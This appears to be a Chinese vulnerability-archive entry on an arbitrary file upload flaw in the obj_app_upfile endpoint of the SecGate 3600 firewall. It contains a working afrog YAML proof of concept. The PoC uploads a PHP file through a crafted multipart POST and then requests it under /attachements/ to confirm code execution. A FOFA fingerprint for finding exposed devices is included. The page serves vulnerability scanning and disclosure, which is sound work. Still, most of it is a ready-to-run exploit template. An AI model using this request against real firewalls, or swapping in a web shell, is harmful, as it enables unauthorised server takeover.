---
title: 'secworld-secgate3600-objappupfile-uploadfile: 网神 SecGate 3600 防火墙 obj_app_upfile 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网神SecGate3600防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-objappupfile-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/42CRPHVXexrrbCMfI0YZP2lrKqQfl_oo4GK7PvB8uqIDocfkfcJeuKuQv0DlnOsvkIFDahgNcgh2ebsaAORpO7QAJzgZEvvl4F44HpVmozTmoK0pk4OrCFSUFbv_kj3vHKAoKil_9WwEEyHQUa_vWw6-ZnqklcOp7XNsLzlWniNxAw7x
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
- https://zhuanlan.zhihu.com/p/649148871
- https://rivers.chaitin.cn/vuldb/21401eb1-5210-43b6-843c-2910c5d54f7d
- https://www.ddpoc.com/DVB-2023-4643.html
- https://github.com/cyf-zzz/iSecSSL360-SetPass_POC
- https://blog.csdn.net/weixin_48539059/article/details/134871696
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E7%BD%91%E7%A5%9ESecGate3600%E9%98%B2%E7%81%AB%E5%A2%99obj_app_upfile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://stack.chaitin.com/vuldb/detail/21401eb1-5210-43b6-843c-2910c5d54f7d
---

# secworld-secgate3600-objappupfile-uploadfile: 网神 SecGate 3600 防火墙 obj_app_upfile 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/42CRPHVXexrrbCMfI0YZP2lrKqQfl_oo4GK7PvB8uqIDocfkfcJeuKuQv0DlnOsvkIFDahgNcgh2ebsaAORpO7QAJzgZEvvl4F44HpVmozTmoK0pk4OrCFSUFbv_kj3vHKAoKil_9WwEEyHQUa_vWw6-ZnqklcOp7XNsLzlWniNxAw7x) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网神SecGate3600防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网神 SecGate 3600 防火墙 obj_app_upfile接口存在任意文件上传漏洞，攻击者通过构造特殊请求包即可获取服务器权限FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="

## PoC

```yaml
id: secworld-secgate3600-objappupfile-uploadfile

info:
  name: 网神 SecGate 3600 防火墙 obj_app_upfile 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    网神 SecGate 3600 防火墙 obj_app_upfile接口存在任意文件上传漏洞，攻击者通过构造特殊请求包即可获取服务器权限
    FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
  tags: secworld,uploadfile
  created: 2023/08/09

set:
  r1: randomLowercase(4)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /?g=obj_app_upfile
      headers: 
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"MAX_FILE_SIZE\"\r\n\
          \r\n\
          10000000\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"upfile\"; filename=\"{{r1}}.php\"\r\n\
          Content-Type: text/plain\r\n\
          \r\n\
          <?php echo {{r2}}*{{r3}};unlink(__FILE__);?>\r\n\
          \r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"submit_post\"\r\n\
          \r\n\
          obj_app_upfile\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"__hash__\"\r\n\
          \r\n\
          0b9d6b1ab7479ab69d9f71b05e0e9445\r\n\
          ------WebKitFormBoundary{{rboundary}}--\r\n\
          "
    expression: response.status == 302 
  r1:
    request:
      method: GET
      path: /attachements/{{r1}}.php
    expression: response.status == 200  && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_secworld-secgate3600-objappupfile-uploadfile-网神-secgate-3600-防火墙-obj-app-upfile-任意文件上传漏洞.yaml`](../../pocs/2025/2025_secworld-secgate3600-objappupfile-uploadfile-网神-secgate-3600-防火墙-obj-app-upfile-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-objappupfile-uploadfile.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
- https://zhuanlan.zhihu.com/p/649148871
- https://rivers.chaitin.cn/vuldb/21401eb1-5210-43b6-843c-2910c5d54f7d
- https://www.ddpoc.com/DVB-2023-4643.html
- https://github.com/cyf-zzz/iSecSSL360-SetPass_POC
- https://blog.csdn.net/weixin_48539059/article/details/134871696
- https://github.com/emadshanab/goby-POC3/blob/master/2023HW/2023.8.9/%E7%BD%91%E7%A5%9ESecGate3600%E9%98%B2%E7%81%AB%E5%A2%99obj_app_upfile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.py
- https://stack.chaitin.com/vuldb/detail/21401eb1-5210-43b6-843c-2910c5d54f7d
